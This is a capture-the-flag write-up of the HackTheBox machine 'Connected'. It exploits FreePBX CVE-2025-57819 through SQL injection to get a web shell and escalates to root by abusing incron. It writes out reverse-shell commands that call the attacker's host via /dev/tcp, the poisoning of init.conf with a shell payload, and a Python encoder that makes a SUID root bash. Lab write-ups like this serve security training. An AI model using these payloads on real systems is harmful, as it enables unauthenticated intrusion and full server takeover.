# Synopsis

**Connected** is an Easy difficulty Linux machine on HackTheBox that simulates a corporate VoIP communications server. Initial enumeration reveals SSH, HTTP, and HTTPS, exposing a **FreePBX 16.0.40.7** instance running on Apache/PHP on CentOS. Initial access is achieved by exploiting **[CVE-2025-57819](https://github.com/MuhammadWaseem29/SQL-Injection-and-RCE_CVE-2025-57819)** (CVSS 9.8), a critical vulnerability in FreePBX's commercial **Endpoint Manager** module for versions 15, 16, and 17: the module's AJAX handler concatenates the `brand` parameter directly into a SQL query without sanitization, and the `FreePBX\modules\endpoint\ajax` path completely bypasses authentication controls. This allows an unauthenticated attacker to perform error-based SQL injection (`EXTRACTVALUE`) with stacked queries to write a malicious command into FreePBX's `cron_jobs` table, achieving remote code execution as the `asterisk` user (uid=999). Privilege escalation abuses a trust chain between `incron`, a privileged script, and a configuration file owned by `asterisk`: the `incron` daemon monitors writes to `/var/spool/asterisk/sysadmin/dahdi_restart`, and upon detecting any change it runs `/usr/sbin/sysadmin_dahdi_restart` as root; that script sources (`source`) the file `/etc/dahdi/init.conf`, which is owned by user `asterisk`. By overwriting `init.conf` with a reverse shell and writing any byte to the watched file, the `incron` trigger fires and a root shell (uid=0) is obtained.

## Skills Required

* Port and service enumeration (Nmap)
* Familiarity with VoIP applications and web admin panels
* Basic understanding of SQL Injection

## Skills Learned

* Exploiting unauthenticated SQL injection in FreePBX Endpoint Manager ([CVE-2025-57819](https://github.com/MuhammadWaseem29/SQL-Injection-and-RCE_CVE-2025-57819))
* Chaining SQLi with a write to the `cron_jobs` table for unauthenticated RCE
* Enumerating file-monitoring daemons (`incron`) for privilege escalation
* Abusing the chain: `incron` trigger → root script → `source` of an attacker-controlled file
* Injecting a reverse shell by poisoning a configuration file (`init.conf`)

## Enumeration

Starting to enumerate the box with the `nmap` tool.

```shell
sudo nmap -p- --open --min-rate 5000 -sS -Pn -sCV -n --disable-arp-ping --source-port 53 -oA target $ip
```

![Enumeration Nmap](writeups/htb/src/connected/Connected_enumeration_nmap.png)

Nmap detects multiple open TCP ports:

| Port | Service | Version                                                       | Notes                                  |
| ---- | ------- | -------------------------------------------------------------- | ---------------------------------------- |
| 22   | SSH     | OpenSSH 7.4 (protocol 2.0)                                     | No credentials                            |
| 80   | HTTP    | Apache httpd 2.4.6 (CentOS), OpenSSL/1.0.2k-fips, PHP/7.4.16  | Redirects → `http://connected.htb/`     |
| 443  | HTTPS   | Apache httpd 2.4.6 (CentOS), OpenSSL/1.0.2k-fips, PHP/7.4.16  | SSL certificate with **CN=pbxconnect**. |

To access the website correctly, the domain `connected.htb` needs to be added to `/etc/hosts` pointing to the target machine's IP address.

### Web application investigation

Accessing the domain `connected.htb`, the **FreePBX 16.0.40.7** main page is identified, from which the admin panel, the **User Control Panel (UCP)**, and the **Operator Panel** can be reached. This confirms that the web application corresponds to a **FreePBX** instance.

![Main Page 80](writeups/htb/src/connected/Connected_main_page_80.png)

After identifying that the application was running **FreePBX 16.0.40.7**, I searched for known vulnerabilities for this version. I found **[CVE-2025-57819](https://github.com/MuhammadWaseem29/SQL-Injection-and-RCE_CVE-2025-57819)**, a critical vulnerability affecting FreePBX versions **15, 16, and 17** (prior to **15.0.66**, **16.0.89**, and **17.0.3**, respectively). The flaw consists of an **unauthenticated SQL injection** that allows bypassing admin panel authentication, manipulating the database, and ultimately achieving **Remote Code Execution (RCE)**. This vulnerability has a **CVSS score of 9.8 (Critical)** and has been actively exploited in the wild.

![Poc CVE](writeups/htb/src/connected/Connected_Poc_cve.png)

### Exploitation

After analyzing the **Proof of Concept (PoC)** to understand how the vulnerability worked, I found a more complete exploit developed by **[watchTowr Labs](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819/blob/main/watchTowr-vs-FreePBX-CVE-2025-57819.py)**, which automates the exploitation process for **CVE-2025-57819**. The script was obtained from the official GitHub repository and run following the options documented by its authors.

![Exploit CVE](writeups/htb/src/connected/Connected_exploit_cve.png)

Once the **web shell** was created, I used it to run a **Bash** payload that established a reverse connection to the attacking machine. To do this, I started a listener with **Penelope** on port **5555** and then sent the payload through the web shell's `cmd` parameter. After running the request, the server successfully established the reverse connection, obtaining an interactive session as user **asterisk**, which confirmed successful exploitation of the vulnerability and allowed continuing with the post-exploitation phase.

```bash
curl -ik 'https://connected.htb/this-is-an-ioc-not-actually-watchTowr-rowaIaldsD9.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/<YOUR_IP>/5555%200%3E%261%27'
```

![Reverse Shell](writeups/htb/src/connected/Connected_reverse_shell.png)

With the **reverse shell** obtained, I gained access to the system as user **asterisk**. From this context it was possible to navigate the filesystem and access the user's home directory, where the **user flag** was stored.

![User Flag](writeups/htb/src/connected/Connected_user_flag.png)

## Foothold

The first thing I did was enumerate binaries with the **SUID** bit set using the `find` command, with the goal of identifying possible privilege escalation vectors. During the review, what caught my attention was that the binary **`/usr/bin/incrontab`** had the SUID bit set, since this utility manages **incron** tables, a service that automatically runs actions when changes occur to files or directories. Because a SUID binary runs its operations with the privileges of its owner (in this case, `root`), I decided to investigate how the service was configured and whether there was any way to abuse this functionality to achieve privilege escalation.

```bash
find / -perm -4000 2>/dev/null
```

![Perm Suspect Found](writeups/htb/src/connected/Connected_perm_suspect_found.png)

I reviewed the rules configured under `/etc/incron.d/`, where I identified two interesting mechanisms that could be leveraged to obtain elevated privileges. The first monitored various files under `/var/spool/asterisk/sysadmin/`, running specific scripts when any of them was modified (`IN_CLOSE_WRITE`). The second watched the `/usr/local/asterisk/incron` directory and delegated the processing of created files to the `sysadmin_manager` binary.

```bash
cat /etc/incron.d/*
ls -la /usr/sbin/sysadmin_dahdi_restart
cat /usr/sbin/sysadmin_dahdi_restart
```

Among the configured rules, the first one that caught my attention was the one corresponding to **`dahdi_restart`**, since any modification to the file `/var/spool/asterisk/sysadmin/dahdi_restart` triggered execution of the script `/usr/sbin/sysadmin_dahdi_restart` with **root** privileges.

```bash
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

Reviewing the script's content, I observed that it stopped Asterisk, restarted the **DAHDI** service, and finally ran `amportal start`. During analysis I confirmed that the restart process used the configuration file `/etc/dahdi/init.conf`, which was writable by user `asterisk`. This suggested a possible escalation vector, since any content added to that file would be interpreted when the service was restarted through the privileged script.

![Config Enumeration](writeups/htb/src/connected/Connected_config_enumeration.png)

I then analyzed the second rule of interest, responsible for processing files created inside `/usr/local/asterisk/incron`.

```bash
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#
```

This configuration means that every time a file is created or modified inside that directory, the program **`sysadmin_manager`** automatically processes its content. After researching how it worked, I discovered it expected commands encoded using a combination of **Base64**, **zlib**, and **JSON**, which were then interpreted by the application to execute various administrative actions. This behavior opened up a second, completely independent path to privilege escalation.

The directories used by **Asterisk** to store the events monitored by `incron`. Inside `/var/spool/asterisk/sysadmin` there were numerous files related to administrative tasks, while `/var/spool/asterisk/incron` was used to process commands sent to the system manager. The large number of files present suggested that both directories were key pieces of the automation mechanism implemented by the system.

```bash
ls -la /var/spool/asterisk/incron
ls -la /var/spool/asterisk/sysadmin
```

![Permition Verify](writeups/htb/src/connected/Connected_permition_verify.png)

## Privilege Escalation

### Abusing `sysadmin_dahdi_restart`

During the analysis I had identified that the file `/etc/dahdi/init.conf` was writable by user `asterisk` and that its content was processed every time the `sysadmin_dahdi_restart` script restarted the **DAHDI** service. Leveraging this behavior, I added a payload to the configuration file to obtain a **reverse shell** when the service was restarted.

```bash
echo -e '\n#\nbash -i >& /dev/tcp/10.10.14.32/4445 0>&1 &\n#' \
>> /etc/dahdi/init.conf
```

Once the payload was injected, all that was needed was to trigger the event that `incron` was monitoring. To do this I modified the `dahdi_restart` file, which caused the privileged script to run automatically.

```bash
touch /var/spool/asterisk/sysadmin/dahdi_restart
```

Modifying the file triggered execution of `sysadmin_dahdi_restart` with **root** privileges. During the service restart, DAHDI processed the content of `init.conf`, executing the previously inserted payload and establishing a reverse connection to my attacking machine. As a result, I obtained a shell with **root** privileges.

![Privilege Scalation](writeups/htb/src/connected/Connected_privilege_scalation.png)

### Abusing `sysadmin_manager`

The second escalation path leveraged the behavior of the `sysadmin_manager` binary, which expected to receive commands encoded through a combination of **JSON**, **zlib**, and **Base64**. To generate a payload in the correct format, I wrote a small Python script that automatically built the structure expected by the application.

```python
import base64
import json
import zlib

cmd = "help; /bin/cp /bin/bash /var/www/html/rootbash; /bin/chmod 4777 /var/www/html/rootbash"

payload = base64.b64encode(
    zlib.compress(
        json.dumps([cmd, "txn"]).encode()
    )
).decode().replace("/", "_")

print(payload)
```

The command included in the payload copied `/bin/bash` to the web directory and set the **SUID** bit on it, subsequently allowing a shell with elevated privileges to be run. Once the payload was generated, I wrote it inside the directory monitored by `incron`, using the filename format expected by `sysadmin_manager`.

```bash
printf "%s" "<payload>" \
> /var/spool/asterisk/incron/api.fwconsole-commands.<payload>
```

After a few seconds, `incron` detected the new file and automatically passed it to `sysadmin_manager`, which decoded the content and executed the command with **root** privileges. As a result, a SUID copy of `/bin/bash` was created, allowing me to obtain a privileged shell — it only needs to be run to gain access as **root**.

```bash
ls -la /var/www/html/rootbash
/var/www/html/rootbash -p
```

![Privilege Scalation Option2](writeups/htb/src/connected/Connected_privilege_scalation_option2.png)

With these two ways of escalating privileges I obtained access as **root**, allowing full control of the system; all that remained was to read the flag located in the `/root` directory, bringing the machine to a close.

![Root Flag](writeups/htb/src/connected/Connected_root_flag.png)